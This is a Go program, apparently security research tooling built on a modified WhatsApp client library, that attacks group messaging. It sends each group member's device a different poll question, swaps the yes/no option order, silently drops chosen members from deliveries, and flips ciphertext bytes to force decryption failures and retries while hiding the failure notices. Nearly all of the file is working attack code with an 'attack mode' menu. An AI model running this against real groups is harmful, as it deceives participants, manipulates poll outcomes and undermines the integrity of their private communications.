package main

import (
	"bufio"
	"context"
	"fmt"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"syscall"

	_ "github.com/mattn/go-sqlite3"
	"github.com/mdp/qrterminal"
	"go.mau.fi/whatsmeow"
	waE2E "go.mau.fi/whatsmeow/proto/waE2E"
	"go.mau.fi/whatsmeow/store/sqlstore"
	"go.mau.fi/whatsmeow/types"
	"go.mau.fi/whatsmeow/types/events"
	waLog "go.mau.fi/whatsmeow/util/log"
	"google.golang.org/protobuf/proto"
)

var messageModifierMap = make(map[string]string)
var groupAddress types.JID
var removedMembers = make(map[string]struct{})
var pollOptionsFlipped bool // not needed currently because it is commented out

type AttackMode int

const (
	ModeNone     AttackMode = iota
	ModeByteFlip            // Flip first byte of ciphertext to cause decryption failure and fallback to E2EE
)

var currentAttackMode = ModeNone

func attackModeName(m AttackMode) string {
	switch m {
	case ModeNone:
		return "None"
	case ModeByteFlip:
		return "ByteFlip"
	default:
		return "Unknown"
	}
}

func eventHandler(evt interface{}) {
	switch v := evt.(type) {
	case *events.Message:
		fmt.Println("Received a message!", v.Message.GetConversation())
	}
}

func main() {
	dbLog := waLog.Stdout("Database", "ERROR", false)
	ctx := context.Background()
	container, err := sqlstore.New(ctx, "sqlite3", "file:examplestore.db?_foreign_keys=on", dbLog)
	if err != nil {
		panic(err)
	}
	// If you want multiple sessions, remember their JIDs and use .GetDevice(jid) or .GetAllDevices() instead.
	deviceStore, err := container.GetFirstDevice(ctx)
	if err != nil {
		panic(err)
	}
	//Set to "DEBUG" to see group IDs (1234..@g.us)
	clientLog := waLog.Stdout("Client", "ERROR", false)
	client := whatsmeow.NewClient(deviceStore, clientLog)
	client.AddEventHandler(eventHandler)

	client.AddEventHandler(func(evt interface{}) {
		handlePollVote(client, evt)
	})

	if client.Store.ID == nil {
		qrChan, _ := client.GetQRChannel(context.Background())
		err = client.Connect()
		if err != nil {
			panic(err)
		}
		for evt := range qrChan {
			if evt.Event == "code" {
				fmt.Println("QR code:", evt.Code)
				qrterminal.GenerateHalfBlock(evt.Code, qrterminal.L, os.Stdout)
			} else {
				fmt.Println("Login event:", evt.Event)
			}
		}
	} else {
		err = client.Connect()
		if err != nil {
			panic(err)
		}
	}

	// Keep decrypt-fail bubbles hidden unless explicitly enabled.
	client.DecryptFailBubble = false

	menu(client)
	c := make(chan os.Signal, 1)
	signal.Notify(c, os.Interrupt, syscall.SIGTERM)
	<-c
	client.Disconnect()
}

func menu(client *whatsmeow.Client) {
	reader := bufio.NewReader(os.Stdin)
	if groupAddress.IsEmpty() {
		fmt.Print("No address set. Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users): ")
		addr, _ := reader.ReadString('\n')
		addr = strings.TrimSpace(addr)
		jid, err := types.ParseJID(addr)
		if err != nil {
			fmt.Println("Invalid JID:", err)
			os.Exit(1)
		}
		groupAddress = jid
		populateModifierMap(client, groupAddress)
	}

	for {
		var targetType string
		if groupAddress.IsEmpty() {
			targetType = "unset"
		} else if groupAddress.Server == types.GroupServer {
			targetType = "group"
		} else {
			targetType = "user"
		}

		active := 0
		overrides := 0
		for k, v := range messageModifierMap {
			if _, removed := removedMembers[k]; removed {
				continue
			}
			active++
			if v != "" && v != "default" {
				overrides++
			}
		}
		excluded := len(removedMembers)

		fmt.Printf("\nStatus: target=%s | mode=%s | devices=%d active, %d excluded | overrides=%d | flip targets=%d\n",
			targetType, attackModeName(currentAttackMode), active, excluded, overrides,
		)
		fmt.Println("\n--- Main Menu ---")
		fmt.Println("1. Create and send poll")
		fmt.Println("2. Set address")
		fmt.Println("3. Edit Poll Creation question for group members")
		fmt.Println("4. Select attack mode (currently", attackModeName(currentAttackMode), ")")
		fmt.Println("5. Remove member from receiving messages (not implemented)")
		fmt.Println("6. Exit")
		fmt.Print("Choice: ")

		line, _ := reader.ReadString('\n')
		choice, _ := strconv.Atoi(strings.TrimSpace(line))

		switch choice {
		case 1:
			if groupAddress.User == "" {
				fmt.Println("Set the address first (option 2).")
				continue
			}
			fmt.Print("Enter poll question: ")
			pollQuest, _ := reader.ReadString('\n')
			pollQuest = strings.TrimSpace(pollQuest)
			if pollQuest == "" {
				fmt.Println("Poll question is empty - nothing sent.")
				continue
			}

			poll := client.BuildPollCreation(pollQuest, []string{"yes", "no"}, 1)

			_, err := client.SendMessage(context.Background(), groupAddress, poll)
			if err != nil {
				fmt.Println("Error sending poll:", err)
			} else {
				fmt.Println("Poll sent!")
			}

		case 2:
			fmt.Print("Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users), (0 to cancel): ")
			addr, _ := reader.ReadString('\n')
			addr = strings.TrimSpace(addr)
			if addr == "0" || addr == "" {
				fmt.Println("Nothing changed.")
				continue
			}
			jid, err := types.ParseJID(addr)
			if err != nil {
				fmt.Println("Invalid JID:", err)
				continue
			}
			groupAddress = jid
			fmt.Println("Address set to:", groupAddress)
			populateModifierMap(client, groupAddress)
			continue
		case 3:
			if groupAddress.IsEmpty() {
				fmt.Println(" Set the group address first.")
				continue
			}
			editMessageContent(client, reader)
		case 4:
			fmt.Println("\n--- Attack Modes ---")
			fmt.Println("1. None - baseline (no modification)")
			fmt.Println("2. ByteFlip - corrupt ciphertext to trigger E2EE fallback")
			fmt.Print("Choice: ")
			mLine, _ := reader.ReadString('\n')
			mChoice, _ := strconv.Atoi(strings.TrimSpace(mLine))
			switch mChoice {
			case 1:
				currentAttackMode = ModeNone
			case 2:
				currentAttackMode = ModeByteFlip
			default:
				fmt.Println("Unknown choice – keeping previous mode.")
			}
			setupCallbacksForMode(client, currentAttackMode)
		case 5:
			removeMember(client, reader)
		case 6:
			fmt.Println("Exiting...")
			client.Disconnect()
			os.Exit(0)
		default:
			fmt.Println("Unknown choice – try again.")
		}

	}
}

func editMessageContent(client *whatsmeow.Client, r *bufio.Reader) {
	if len(messageModifierMap) == 0 {
		populateModifierMap(client, groupAddress)
	}

	keys := make([]string, 0, len(messageModifierMap))
	for key := range messageModifierMap {
		keys = append(keys, key)
	}
	sort.Strings(keys)

	fmt.Println("\n--- Members & Messages ---")
	for i, key := range keys {
		fmt.Printf("%d. %s : %s\n", i+1, key, messageModifierMap[key])
	}
	fmt.Print("Choose a member (0 to cancel): ")

	line, _ := r.ReadString('\n')
	choice, _ := strconv.Atoi(strings.TrimSpace(line))
	if choice == 0 {
		return
	}
	if choice < 1 || choice > len(keys) {
		fmt.Println("choice out of range.")
		return
	}

	// Resolve selected key.
	selectedKey := keys[choice-1]
	fmt.Printf("New message for %s: ", selectedKey)
	newMsg, _ := r.ReadString('\n')
	newMsg = strings.TrimSpace(newMsg)
	if newMsg == "" {
		fmt.Println("Empty message – nothing changed.")
		return
	}
	messageModifierMap[selectedKey] = newMsg
	fmt.Println("Message updated")
}

func setupCallbacksForMode(client *whatsmeow.Client, mode AttackMode) {
	client.PlaintextModifierCallback = nil
	client.ByteFlipCallback = nil
	client.ParticipantFilterCallback = nil
	client.PreRetryCallback = nil

	if mode == ModeNone {
		return
	}

	messageModifier(client)

	if mode == ModeByteFlip {
		client.ByteFlipCallback = func(jid types.JID, ciphertext []byte) []byte {
			// Never corrupt anything going to your own (other) devices.
			if isOwnDevice(client, jid) {
				return ciphertext
			}

			if len(ciphertext) > 0 {
				ciphertext[0] ^= 0xFF
			}
			return ciphertext
		}
	}

}

func messageModifier(client *whatsmeow.Client) {
	client.PlaintextModifierCallback = func(jid types.JID, original []byte) []byte {
		// Normalize LID to PN for consistent keying.
		var keyJID types.JID
		if jid.Server == types.HiddenUserServer {
			pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid)
			if err != nil {
				fmt.Println("Error resolving LID to PN JID:", err)
				return original
			}
			if pn.IsEmpty() {
				fmt.Println("Resolved PN JID is empty")
				return original
			}
			keyJID = pn
			keyJID.Device = jid.Device
			keyJID.RawAgent = jid.RawAgent
		} else {
			keyJID = jid
		}

		question := messageModifierMap[keyJID.String()]
		// No entry or empty question: send the ORIGINAL message unmodified.
		if question == "" {
			return original
		}

		// options := []string{"yes", "no"}
		// if pollOptionsFlipped {
		// 	options = []string{"no", "yes"}
		// }
		// pollOptionsFlipped = !pollOptionsFlipped

		options := []string{"no", "yes"}

		pollMsg := client.BuildPollCreation(
			question, // override text becomes the poll question
			options,  // poll options
			1,        // max selectable options
		)
		if b, err := proto.Marshal(pollMsg); err == nil {
			return b
		}
		return original
	}

	client.ParticipantFilterCallback = func(allDevices []types.JID) []types.JID {
		var filtered []types.JID
		for _, d := range allDevices {
			if _, skip := removedMembers[deviceKey(client, d)]; skip {
				continue
			}
			filtered = append(filtered, d)
		}
		return filtered
	}

	client.PreRetryCallback = func(
		receipt *events.Receipt,
		messageID types.MessageID,
		retryCount int,
		originalMsg *waE2E.Message,
	) bool {
		base := receipt.Sender
		matchJID := base
		if base.Server == types.HiddenUserServer {
			if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), base); err == nil && !pn.IsEmpty() {
				pn.Device = base.Device
				pn.RawAgent = base.RawAgent
				matchJID = pn
			}
		}

		if _, removed := removedMembers[matchJID.String()]; removed {
			return false // Not sending to removed members
		}
		return true
	}
}

func populateModifierMap(client *whatsmeow.Client, groupJID types.JID) {
	ctx := context.Background()

	meta, err := client.GetGroupInfo(ctx, groupJID)
	if err != nil {
		fmt.Println("Could not fetch group info:", err)
		return
	}

	var participants []types.JID
	for _, p := range meta.Participants {
		userJID := p.JID.ToNonAD()
		if client.Store.ID != nil && userJID.User == client.Store.ID.User {
			continue
		}
		participants = append(participants, userJID)
	}

	devices, err := client.GetUserDevicesContext(ctx, participants)
	if err != nil {
		fmt.Println("Could not fetch devices:", err)
		return
	}
	newMap := make(map[string]string, len(devices))
	for _, dev := range devices {
		newMap[deviceKey(client, dev)] = "default"
	}

	messageModifierMap = newMap
	fmt.Printf("Modifier map filled with %d devices.\n", len(messageModifierMap))
}

func removeMember(client *whatsmeow.Client, reader *bufio.Reader) {
	if len(messageModifierMap) == 0 {
		populateModifierMap(client, groupAddress)
	}
	fmt.Println("Select a member to remove from receiving messages:")
	members := make([]string, 0, len(messageModifierMap))
	for key := range messageModifierMap {
		members = append(members, key)
	}
	sort.Strings(members)
	for i, member := range members {
		fmt.Printf("%d. %s\n", i+1, member)
	}
	fmt.Print("Choice: ")
	line, _ := reader.ReadString('\n')
	choice, _ := strconv.Atoi(strings.TrimSpace(line))
	if choice < 1 || choice > len(members) {
		fmt.Println("Invalid choice.")
		return
	}
	selectedKey := members[choice-1]
	delete(messageModifierMap, selectedKey)
	removedMembers[selectedKey] = struct{}{}
	fmt.Printf("Member %s removed from receiving messages.\n", selectedKey)
}

func deviceKey(client *whatsmeow.Client, jid types.JID) string {
	nj := normalizeToPNWithDevice(client, jid)
	return nj.String()
}

func normalizeToPNWithDevice(client *whatsmeow.Client, jid types.JID) types.JID {
	res := jid
	if jid.Server == types.HiddenUserServer {
		if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid); err == nil && !pn.IsEmpty() {
			pn.Device = jid.Device
			pn.RawAgent = jid.RawAgent
			res = pn
		}
	}
	return res
}

// isOwnDevice reports whether jid belongs to this account (any linked device).
func isOwnDevice(client *whatsmeow.Client, jid types.JID) bool {
	if client.Store == nil || client.Store.ID == nil {
		return false
	}
	if jid.User == client.Store.ID.User {
		return true
	}
	nj := normalizeToPNWithDevice(client, jid)
	return nj.User == client.Store.ID.User
}

// prints information about the incoming vote
func handlePollVote(client *whatsmeow.Client, evt interface{}) {
	msg, ok := evt.(*events.Message)
	if !ok {
		return
	}

	update := msg.Message.GetPollUpdateMessage()
	if update == nil {
		return
	}

	key := update.GetPollCreationMessageKey()

	fmt.Println("\n--- Incoming Poll Vote ---")
	fmt.Println("Chat:", msg.Info.Chat)
	fmt.Println("Voter:", msg.Info.Sender)
	fmt.Println("Poll ID:", key.GetID())
	fmt.Println("Poll Sender:", key.GetParticipant())
	fmt.Println("FromMe:", key.GetFromMe())
	fmt.Println("Poll question Hash:", update.Metadata.GetPollNameHash())

	vote, err := client.DecryptPollVote(
		context.Background(),
		msg,
	)

	if err != nil {
		fmt.Println("Vote decryption failed:", err)
		return
	}

	fmt.Println("Decrypted vote:")

	for _, hash := range vote.GetSelectedOptions() {
		fmt.Printf("Selected option hash: %x\n", hash)
	}
}
